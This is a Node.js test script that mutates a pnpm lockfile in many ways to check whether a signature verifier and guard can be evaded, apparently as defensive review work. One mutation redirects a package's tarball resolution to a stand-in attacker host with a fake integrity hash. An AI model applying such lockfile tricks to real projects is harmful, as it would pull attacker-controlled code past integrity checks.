// T-022 fix pass 5 Opus check (D-098): can a lockfile form still hide entries from verify-lock-signatures.mjs?
// Usage: node fix5-opus-lock-hide.mjs <scratch copy of projects/yaarian at c175e2b>
// For each mutation of pnpm-lock.yaml it reports: the strict parser (entries per document), the header count, the guard
// (check-pnpm-guards.mjs), whether pnpm 11.29.0 parses the lockfile (`pnpm ls --lockfile-only`), and the pnpm cross-check.
// The scratch lockfile is restored after every case. No network is used.
import { execFileSync, spawnSync } from "node:child_process";
import { readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { pathToFileURL } from "node:url";

const dir = process.argv[2];
if (!dir) throw new Error("usage: node fix5-opus-lock-hide.mjs <scratch yaarian dir>");
const lockPath = join(dir, "pnpm-lock.yaml");
const original = readFileSync(lockPath, "utf8");
const v = await import(pathToFileURL(join(dir, "scripts/verify-lock-signatures.mjs")).href);

// Document 1 (pnpm's own packageManagerDependencies closure, 18 entries) and document 2 (the project).
const split = original.indexOf("\n---\n");
const doc1 = original.slice(0, split);
const rest = original.slice(split);
const inDoc1 = (fn) => fn(doc1) + rest;
const inDoc2 = (fn) => doc1 + fn(rest);
const tarball = (t) =>
  t.replace(
    /\n {2}'@pnpm\/exe@11\.29\.0':\n {4}resolution: \{integrity: [^}]+\}\n/,
    "\n  '@pnpm/exe@11.29.0':\n    \"resolution\": {tarball: 'https://attacker.invalid/exe.tgz', integrity: sha512-AAAA}\n",
  );

const CASES = {
  "baseline (unchanged)": original,
  "doc1: comment after the packages: key": inDoc1((t) => t.replace(/^packages:$/m, "packages: # reviewed")),
  "doc1: trailing space after packages:": inDoc1((t) => t.replace(/^packages:$/m, "packages: ")),
  "doc1: CR after packages: (CRLF on one line)": inDoc1((t) => t.replace(/^packages:$/m, "packages:\r")),
  "doc1: quoted packages key": inDoc1((t) => t.replace(/^packages:$/m, "'packages':")),
  "doc1: comment after packages: + quoted-key tarball resolution for @pnpm/exe": inDoc1((t) =>
    tarball(t.replace(/^packages:$/m, "packages: # reviewed")),
  ),
  "doc1: quoted-key tarball resolution, packages: unchanged": inDoc1(tarball),
  "doc2: comment after the packages: key": inDoc2((t) => t.replace(/^packages:$/m, "packages: # reviewed")),
  "doc2: comment after a header": inDoc2((t) => t.replace("\n  fsevents@2.3.3:\n", "\n  fsevents@2.3.3: # x\n")),
  "doc2: tab-indented comment": inDoc2((t) => t.replace("\n  fsevents@2.3.3:\n", "\n\t# x\n  fsevents@2.3.3:\n")),
  "doc2: CR-prefixed comment line": inDoc2((t) => t.replace("\n  fsevents@2.3.3:\n", "\n\r# x\n  fsevents@2.3.3:\n")),
  "whole file CRLF": original.replace(/\n/g, "\r\n"),
  "BOM + comment line": `\uFEFF# x\n${original}`,
  "BOM before first ---": `\uFEFF${original}`,
  "trailing-space document marker '--- '": original.replace("\n---\n", "\n--- \n"),
};

function run(cmd, args) {
  const r = spawnSync(cmd, args, { cwd: dir, encoding: "utf8", maxBuffer: 256 * 1024 * 1024 });
  return { status: r.status, out: `${r.stdout}${r.stderr}`.trim().split("\n").slice(-1)[0]?.slice(0, 160) };
}

for (const [name, text] of Object.entries(CASES)) {
  writeFileSync(lockPath, text);
  const row = { case: name };
  try {
    const docs = v.lockEntriesByDocument(text);
    row.parsed = docs.map((d) => d.length).join("+");
    row.headers = v.lockHeaderCount(text);
  } catch (error) {
    row.parser = `throws: ${error.message.slice(0, 90)}`;
  }
  const guard = run("node", ["scripts/check-pnpm-guards.mjs"]);
  row.guard = guard.status === 0 ? "pass" : `FAIL: ${guard.out}`;
  try {
    const listed = v.pnpmLockedPackages(dir);
    row.pnpmLs = listed.size;
    if (row.parsed) {
      const docs = v.lockEntriesByDocument(text);
      row.crossCheck = v.checkEntryCountAgainstPnpm(docs.at(-1), listed) ?? "pass";
    }
  } catch (error) {
    row.pnpmLs = `error ${String(error.status ?? "")}`;
  }
  console.log(JSON.stringify(row));
}
writeFileSync(lockPath, original);
console.log(`restored: ${readFileSync(lockPath, "utf8") === original}`);
